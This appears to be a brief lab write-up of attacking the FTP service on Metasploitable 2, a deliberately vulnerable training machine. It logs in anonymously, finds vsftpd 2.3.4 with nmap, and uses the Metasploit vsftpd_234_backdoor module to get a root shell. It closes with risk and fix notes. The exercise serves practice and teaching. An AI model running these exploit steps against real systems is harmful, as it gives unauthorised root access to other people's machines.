FTP Attack - Metasploitable 2
Target:<ip target> - Port 21
and found ftp-anon: Anonymous FTP login allowed
ftp <ip target> 

Name (192.168.240.129:kali): Anonymous
331 Please specify the password.
Password: Anonymous or (enter)

but not found important things 

Found
vsftpd 2.3.4 - Backdoor RCE -> root

Proof
nmap -sV 192.168.240.129
# 21/tcp open ftp vsftpd 2.3.4
nmap

use exploit/unix/ftp/vsftpd_234_backdoor
setg rhosts 192.168.240.129
run
exploit
exploit

whoami
# root
root

Risk
RCE as root without login.

Fix
Update vsftpd, don't expose FTP.

